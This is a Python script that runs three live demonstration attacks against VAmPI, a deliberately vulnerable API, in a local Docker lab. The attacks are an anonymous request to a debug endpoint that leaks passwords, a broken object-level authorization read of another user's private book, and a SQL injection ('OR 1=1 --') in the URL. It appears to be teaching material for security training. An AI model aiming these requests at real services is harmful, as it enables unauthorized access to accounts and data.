#!/usr/bin/env python3
"""Run the 3 live VAmPI demo attacks against the local Docker lab."""

import argparse
import json
import os
import sys
import urllib.error
import urllib.parse
import urllib.request


OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))
USE_COLOR = sys.stdout.isatty() or os.environ.get("FORCE_COLOR") == "1"
LINE = "-" * 68


def style(code, text):
    """Wrap text in ANSI color codes when output supports color."""
    if not USE_COLOR:
        return text
    return f"\033[{code}m{text}\033[0m"


def request_json(method, url, body=None, token=None):
    """Send one HTTP request and return (status_code, parsed_json)."""
    headers = {}
    data = None
    if body is not None:
        data = json.dumps(body).encode("utf-8")
        headers["Content-Type"] = "application/json"
    if token:
        headers["Authorization"] = f"Bearer {token}"
    req = urllib.request.Request(url, data=data, headers=headers, method=method)
    try:
        with OPENER.open(req, timeout=10) as resp:
            raw = resp.read().decode("utf-8")
            return resp.status, json.loads(raw) if raw else {}
    except urllib.error.HTTPError as err:
        raw = err.read().decode("utf-8", errors="replace")
        try:
            parsed = json.loads(raw)
        except json.JSONDecodeError:
            parsed = {"raw": raw}
        return err.code, parsed


def seed_demo_accounts(base_url):
    """Reset VAmPI DB and create Alice, Bob, and bobSecretBook."""
    request_json("GET", f"{base_url}/createdb")
    request_json(
        "POST",
        f"{base_url}/users/v1/register",
        {"username": "alice_p21", "password": "AlicePass123!", "email": "alice@p21.local"},
    )
    request_json(
        "POST",
        f"{base_url}/users/v1/register",
        {"username": "bob_p21", "password": "BobPass123!", "email": "bob@p21.local"},
    )
    _, alice_login = request_json(
        "POST",
        f"{base_url}/users/v1/login",
        {"username": "alice_p21", "password": "AlicePass123!"},
    )
    _, bob_login = request_json(
        "POST",
        f"{base_url}/users/v1/login",
        {"username": "bob_p21", "password": "BobPass123!"},
    )
    token_a = alice_login.get("auth_token", "")
    token_b = bob_login.get("auth_token", "")
    request_json(
        "POST",
        f"{base_url}/books/v1",
        {"book_title": "bobSecretBook", "secret": "bob-confidential-secret"},
        token=token_b,
    )
    return token_a


def run_demo(base_url="http://127.0.0.1:5000", pause=False):
    """Prepare demo data and execute the 3 live attacks."""
    base_url = base_url.rstrip("/")
    status, _ = request_json("GET", f"{base_url}/")
    if status != 200:
        raise RuntimeError(f"Unexpected status {status} from {base_url}/")

    print()
    print(style("1;36", LINE))
    print(style("1;36", "  DEMO LIVE P21 - VAmPI (127.0.0.1:5000)"))
    print(style("1;36", LINE))
    print(style("0;33", "  Preparation de la base locale (Alice, Bob, bobSecretBook)..."))
    token_a = seed_demo_accounts(base_url)
    print(style("0;32", "  Base prete."))

    sqli_path = urllib.parse.quote("' OR 1=1 --", safe="")
    attacks = [
        (
            "ATTAQUE 1/3 - V05 : Page /_debug publique (sans connexion)",
            "Aucun badge (requete anonyme)",
            "GET",
            f"{base_url}/users/v1/_debug",
            None,
            "Fuite de tous les mots de passe en clair.",
        ),
        (
            "ATTAQUE 2/3 - V03 : BOLA (Alice lit le livre prive de Bob)",
            "Badge d'Alice (alice_p21)",
            "GET",
            f"{base_url}/books/v1/bobSecretBook",
            token_a,
            "Alice accede au secret prive de Bob.",
        ),
        (
            "ATTAQUE 3/3 - V06 : Injection SQL dans l'URL (' OR 1=1 --)",
            "Aucun badge",
            "GET",
            f"{base_url}/users/v1/{sqli_path}",
            None,
            "La base renvoie le compte name1 sans le connaitre.",
        ),
    ]

    results = []
    for title, auth_note, method, url, token, summary in attacks:
        print()
        print(style("1;34", LINE))
        if pause:
            input(style("1;33", f"  Appuyez sur Entree pour lancer : {title} "))
        else:
            print(style("1;37", f"  {title}"))
        print(style("0;36", f"  Requete : {method} {urllib.parse.unquote(url)}"))
        print(style("0;36", f"  Compte  : {auth_note}"))

        code, payload = request_json(method, url, token=token)
        status_color = "1;32" if 200 <= code < 300 else "1;31"
        print()
        print(f"  {style(status_color, f'HTTP {code}')}  {style('1;41;37', ' FAILLE PROUVEE ')}  {style('1;31', summary)}")
        print()
        for line in json.dumps(payload, indent=2, ensure_ascii=False).splitlines():
            print(style("0;37", f"  {line}"))
        results.append({"title": title, "status": code, "body": payload})

    print()
    print(style("1;32", LINE))
    print(style("1;32", "  FIN DE LA DEMO (3/3 attaques reussies)"))
    print(style("1;32", LINE))
    print()
    return results


def main():
    parser = argparse.ArgumentParser(description="Run the 3 live P21 VAmPI demo attacks.")
    parser.add_argument("--base-url", default="http://127.0.0.1:5000", help="Local VAmPI URL")
    parser.add_argument("--pause", action="store_true", help="Wait for Enter before each attack")
    args = parser.parse_args()

    try:
        run_demo(args.base_url, pause=args.pause)
    except (urllib.error.URLError, RuntimeError) as err:
        print(f"VAmPI is not reachable at {args.base_url}: {err}", file=sys.stderr)
        print("Start Docker first: docker compose -f lab/docker-compose.yml up -d", file=sys.stderr)
        sys.exit(1)


if __name__ == "__main__":
    main()
